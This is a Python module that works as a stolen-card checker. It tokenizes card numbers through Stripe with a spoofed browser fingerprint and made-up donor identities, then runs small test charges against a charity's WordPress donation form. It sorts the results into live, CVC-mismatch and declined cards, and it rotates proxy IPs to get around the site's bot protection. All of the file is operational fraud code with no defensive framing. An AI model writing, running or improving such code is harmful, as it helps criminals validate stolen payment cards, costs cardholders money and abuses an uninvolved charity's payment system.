import os
import random
import re
import string
import time
import uuid
from typing import Any
from urllib.parse import urlparse

from ubb.func import http

UA = (
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/604.1"
)


def _gateway() -> dict[str, str]:
    key = os.getenv("STRIPE_PUBLISHABLE_KEY", "").strip()
    url = os.getenv("STRIPE_CHARGE_URL", "").strip()
    if not key or not url:
        raise ValueError(
            "Set STRIPE_PUBLISHABLE_KEY and STRIPE_CHARGE_URL. "
            "The legacy breslov pk_live key in source is expired (api_key_expired)."
        )
    return {"publishable_key": key, "charge_url": url}


def _normalize_expiry(month: str, year: str) -> tuple[str, str]:
    mm = month.strip()
    if mm.isdigit():
        mm = str(int(mm))
    yy = year.strip()
    if len(yy) == 4 and yy.isdigit():
        yy = yy[-2:]
    return mm, yy


def _charge_origin(charge_url: str) -> str:
    parsed = urlparse(charge_url)
    if not parsed.scheme or not parsed.netloc:
        return "https://bodhicitta-vihara.com"
    return f"{parsed.scheme}://{parsed.netloc}"


def _build_charge_payload(charge_url: str, identity: dict[str, str], token_id: str, amount: int) -> dict:
    form_name = os.getenv("STRIPE_FORM_NAME", "").strip()
    if not form_name:
        form_name = "Donation" if "bodhicitta-vihara.com" in charge_url else "Donate"

    payload: dict[str, Any] = {
        "action": "wp_full_stripe_payment_charge",
        "formName": form_name,
        "fullstripe_name": identity["name"],
        "fullstripe_email": identity["email"],
        "fullstripe_custom_amount": amount,
        "stripeToken": token_id,
    }
    extended = os.getenv("STRIPE_CHARGE_EXTENDED", "").strip().lower() in {"1", "true", "yes"}
    if extended or "bodhicitta-vihara.com" in charge_url:
        payload.update(
            {
                "amount": 0,
                "isCustom": 1,
                "formDoRedirect": 1,
                "showAddress": 0,
                "sendEmailReceipt": 1,
            }
        )
        redirect_post = os.getenv("STRIPE_FORM_REDIRECT_POST_ID", "").strip()
        if redirect_post.isdigit():
            payload["formRedirectPostID"] = redirect_post
        elif "bodhicitta-vihara.com" in charge_url:
            payload["formRedirectPostID"] = 1556
    return payload


def _charge_headers(charge_url: str) -> dict[str, str]:
    origin = _charge_origin(charge_url)
    referer = os.getenv("STRIPE_CHARGE_REFERER", "").strip()
    if not referer:
        referer = (
            f"{origin}/donate/single-donation/"
            if "bodhicitta-vihara.com" in charge_url
            else f"{origin}/"
        )
    return {
        "user-agent": UA,
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "accept": "application/json, text/javascript, */*; q=0.01",
        "accept-language": "en-US,en;q=0.9",
        "origin": origin,
        "referer": referer,
        "x-requested-with": "XMLHttpRequest",
    }


def _identity() -> dict[str, str]:
    letters = string.ascii_lowercase
    first = "".join(random.choice(letters) for _ in range(6))
    last = "".join(random.choice(letters) for _ in range(6))
    return {"name": f"{first}+{last}", "email": f"{first}.{last}@gmail.com"}


async def _proxy_exit_ip(session: str | None = None) -> str | None:
    """Exit IP of the configured proxy (the IP used for the charge call).

    Returns None when no proxy is set. The echo host is non-Stripe, so it is
    routed through the proxy like the charge call. Passing the same `session`
    as the charge makes the reported IP match the IP used for the charge.
    """
    if not http.proxy_enabled():
        return None
    try:
        res = await http.get("https://ipv4.icanhazip.com", session=session)
        ip = (res.text or "").strip()
        return ip[:45] or None
    except Exception:
        return None


# WAF/bot-protection blocks (e.g. Imunify360) reject the request at the edge
# before it reaches the WP charge handler, so the Stripe token is never
# consumed and the card can be safely retried from a different proxy exit IP.
_BOT_BLOCK_FRAGMENTS = (
    "imunify360",
    "bot-protection",
    "bot protection",
    "should be whitelisted",
    "access denied",
)


def _is_bot_block(status_code: int, text: str) -> bool:
    if status_code != 403:
        return False
    lowered = (text or "").lower()
    return any(fragment in lowered for fragment in _BOT_BLOCK_FRAGMENTS)


def _charge_retries() -> int:
    raw = os.getenv("STRIPE_CHARGE_RETRIES", "").strip()
    if raw.isdigit() and int(raw) > 0:
        return int(raw)
    return 3


_CCN_ERROR_CODES = frozenset({"incorrect_cvc", "invalid_cvc"})
_CCN_DECLINE_CODES = frozenset({"incorrect_cvc", "invalid_cvc"})

_CCN_TEXT_FRAGMENTS = (
    "security code is incorrect",
    "security code is invalid",
    "security code",
    "incorrect_cvc",
    "invalid_cvc",
    "incorrect cvc",
    '"cvc_check":"fail"',
    '"cvc_check": "fail"',
    "verification code",
)


def _charge_text_implies_ccn(text: str) -> bool:
    lowered = text.lower()
    return any(fragment in lowered for fragment in _CCN_TEXT_FRAGMENTS)


def _token_error_implies_ccn(err: Any) -> bool:
    if not isinstance(err, dict):
        return False
    code = err.get("code")
    if isinstance(code, str) and code in _CCN_ERROR_CODES:
        return True
    decline = err.get("decline_code")
    if isinstance(decline, str) and decline in _CCN_DECLINE_CODES:
        return True
    message = err.get("message")
    return isinstance(message, str) and _charge_text_implies_ccn(message)


def _embedded_ccn_codes(text: str) -> set[str]:
    if not text:
        return set()
    found: set[str] = set()
    for match in re.finditer(
        r'"(?:decline_code|code)"\s*:\s*"(incorrect_cvc|invalid_cvc)"',
        text,
        flags=re.IGNORECASE,
    ):
        found.add(match.group(1).lower())
    return found


def _stripe_session(session: str | None) -> str | None:
    """Use sticky proxy session on Stripe calls when enabled (residential token IP)."""
    if session and (http.stripe_proxy_all() or http.stripe_token_via_proxy()):
        return session
    return None


def _charge_user_message(charge_json: Any, charge_res) -> str:
    if isinstance(charge_json, dict):
        for key in ("msg", "message"):
            value = charge_json.get(key)
            if isinstance(value, str) and value.strip():
                return value
    return charge_res.text[:500]


def _legacy_generic_ccn_enabled(charge_url: str) -> bool:
    """Bodhicitta's wp-full-stripe-old plugin maps every Stripe decline to a
    generic ajax msg, so wrong-CVV (CCN) never surfaces as 'security code'."""
    flag = os.getenv("STRIPE_LEGACY_CCN", "").strip().lower()
    if flag in {"0", "false", "no"}:
        return False
    if flag in {"1", "true", "yes"}:
        return True
    return "bodhicitta-vihara.com" in charge_url


def _legacy_generic_decline_message(message: str) -> bool:
    lowered = (message or "").lower()
    if "security code" in lowered:
        return False
    if "incorrect_number" in lowered or "invalid number" in lowered:
        return False
    if "expired" in lowered:
        return False
    if "insufficient" in lowered and "fund" in lowered:
        return False
    return "your card was declined" in lowered or (
        "there was an error processing your payment" in lowered and "declined" in lowered
    )


def resolve_outcome(
    charge_text: str,
    *,
    cvc_check: str | None = None,
    token_error_code: str | None = None,
    token_decline_code: str | None = None,
    charge_message: str | None = None,
    legacy_generic_ccn: bool = False,
) -> str:
    lowered = charge_text.lower()
    if "true" in lowered or "payment successful" in lowered:
        return "live"
    if "purchase" in lowered or "funds" in lowered:
        return "valid"
    if token_error_code in _CCN_ERROR_CODES:
        return "ccn"
    if token_decline_code in _CCN_DECLINE_CODES:
        return "ccn"
    if cvc_check == "fail":
        return "ccn"
    if _embedded_ccn_codes(charge_text):
        return "ccn"
    if _charge_text_implies_ccn(charge_text):
        return "ccn"
    # wp-full-stripe-old: charge reached Stripe, token was valid, but ajax msg is
    # always generic — treat as CCN unless Stripe already passed CVC on the token.
    if (
        legacy_generic_ccn
        and cvc_check != "pass"
        and _legacy_generic_decline_message(charge_message or charge_text)
    ):
        return "ccn"
    if "declined" in lowered:
        return "declined"
    return "declined"


def _ccn_result(
    *,
    message: str,
    brand: Any,
    country: Any,
    client_ip: str | None,
    proxy_ip: str | None,
    cvc_check: str | None,
    amount: int,
    started: float,
) -> dict[str, Any]:
    return {
        "outcome": "ccn",
        "message": message,
        "brand": brand,
        "country": country,
        "cvc_check": cvc_check,
        "client_ip": client_ip,
        "proxy_ip": proxy_ip,
        "amount": amount,
        "elapsed": round(time.perf_counter() - started, 2),
    }


def _stripe_api_error(payload: dict, fallback: str) -> str:
    if not isinstance(payload, dict):
        return fallback
    err = payload.get("error")
    if isinstance(err, dict):
        parts = [err.get("message"), err.get("code")]
        text = ": ".join(p for p in parts if p)
        if text:
            return text
    return fallback


async def check_card(
    number: str,
    month: str,
    year: str,
    cvc: str,
    amount: int = 1,
    session: str | None = None,
) -> dict[str, Any]:
    started = time.perf_counter()
    gateway = _gateway()
    identity = _identity()
    month, year = _normalize_expiry(month, year)
    charge_url = gateway["charge_url"]
    amount_env = os.getenv("STRIPE_DONATION_AMOUNT", "").strip()
    if amount_env.isdigit():
        amount = int(amount_env)

    proxy_session = _stripe_session(session)
    fingerprint = await http.post(
        "https://m.stripe.com/6",
        pdata={},
        headers={
            "user-agent": UA,
            "accept": "application/json, text/plain, */*",
            "content-type": "application/x-www-form-urlencoded",
        },
        session=proxy_session,
    )
    fp_body = fingerprint.json()
    if not isinstance(fp_body, dict):
        raise ValueError(f"Stripe fingerprint failed: {fingerprint.text[:200]}")
    for key in ("guid", "muid", "sid"):
        if key not in fp_body:
            raise ValueError(f"Stripe fingerprint failed: {fingerprint.text[:200]}")
    guid, muid, sid = fp_body["guid"], fp_body["muid"], fp_body["sid"]

    token_payload = {
        "guid": guid,
        "muid": muid,
        "sid": sid,
        "key": gateway["publishable_key"],
        "card[name]": identity["name"],
        "card[number]": number,
        "card[exp_month]": month,
        "card[exp_year]": year,
        "card[cvc]": cvc,
        "time_on_page": str(random.randint(12_000, 90_000)),
        "pasted_fields": "number",
        "payment_user_agent": "stripe.js/bdb5ab0; stripe-js-v3/bdb5ab0; card-element",
    }
    token_res = await http.post(
        "https://api.stripe.com/v1/tokens",
        pdata=token_payload,
        headers={
            "user-agent": UA,
            "content-type": "application/x-www-form-urlencoded",
            "accept": "application/json",
            "origin": "https://js.stripe.com",
            "referer": "https://js.stripe.com/",
        },
        session=proxy_session,
    )
    token_body = token_res.json()
    if not isinstance(token_body, dict):
        raise ValueError(f"Stripe token: {token_res.text[:300]}")
    if "id" not in token_body:
        err = token_body.get("error")
        message = _stripe_api_error(token_body, token_res.text[:300])
        if _token_error_implies_ccn(err):
            card = err.get("card") if isinstance(err, dict) else None
            if not isinstance(card, dict):
                card = {}
            proxy_ip = await _proxy_exit_ip(session) if http.proxy_enabled() else None
            return _ccn_result(
                message=message,
                brand=card.get("brand"),
                country=card.get("country"),
                client_ip=None,
                proxy_ip=proxy_ip,
                cvc_check=None,
                amount=amount,
                started=started,
            )
        raise ValueError(f"Stripe token: {message}")

    token_id = token_body["id"]
    client_ip = token_body.get("client_ip")
    if not isinstance(client_ip, str):
        client_ip = None
    card = token_body.get("card") or {}
    if not isinstance(card, dict):
        card = {}
    cvc_check = card.get("cvc_check")
    if not isinstance(cvc_check, str):
        cvc_check = None

    if cvc_check == "fail":
        proxy_ip = await _proxy_exit_ip(session) if http.proxy_enabled() else None
        return _ccn_result(
            message="Stripe security code check failed at tokenization (cvc_check: fail).",
            brand=card.get("brand"),
            country=card.get("country"),
            client_ip=client_ip,
            proxy_ip=proxy_ip,
            cvc_check=cvc_check,
            amount=amount,
            started=started,
        )

    charge_payload = _build_charge_payload(charge_url, identity, token_id, amount)
    charge_headers = _charge_headers(charge_url)
    charge_cookies = {
        "stripe_mid": muid,
        "stripe_sid": sid,
        "__stripe_mid": muid,
        "__stripe_sid": sid,
    }

    # Retry WAF/bot-protection 403s on a fresh proxy exit IP (token is still
    # unused, since the block happens before the charge handler runs).
    max_attempts = _charge_retries() if http.proxy_enabled() else 1
    charge_session = session
    charge_res = None
    proxy_ip = None
    for attempt in range(max_attempts):
        proxy_ip = await _proxy_exit_ip(charge_session)
        charge_res = await http.post(
            charge_url,
            pdata=charge_payload,
            headers=charge_headers,
            cookies=charge_cookies,
            session=charge_session,
        )
        if (
            http.proxy_enabled()
            and attempt + 1 < max_attempts
            and _is_bot_block(charge_res.status_code, charge_res.text)
        ):
            charge_session = uuid.uuid4().hex[:12]
            continue
        break
    charge_json = None
    try:
        charge_json = charge_res.json()
        message = _charge_user_message(charge_json, charge_res)
        if charge_json is not None and not isinstance(charge_json, dict):
            message = f"{charge_json}"
    except ValueError:
        charge_json = None
        message = charge_res.text[:500]

    if charge_res.status_code >= 400:
        message = f"HTTP {charge_res.status_code}: {message}"[:500]

    classify_text = charge_res.text
    if isinstance(charge_json, dict):
        classify_text = f"{classify_text}\n{charge_json}"

    legacy_ccn = _legacy_generic_ccn_enabled(charge_url)
    return {
        "outcome": resolve_outcome(
            classify_text,
            cvc_check=cvc_check,
            charge_message=message,
            legacy_generic_ccn=legacy_ccn,
        ),
        "message": message,
        "brand": card.get("brand"),
        "country": card.get("country"),
        "cvc_check": cvc_check,
        "client_ip": client_ip,
        "proxy_ip": proxy_ip,
        "amount": amount,
        "elapsed": round(time.perf_counter() - started, 2),
    }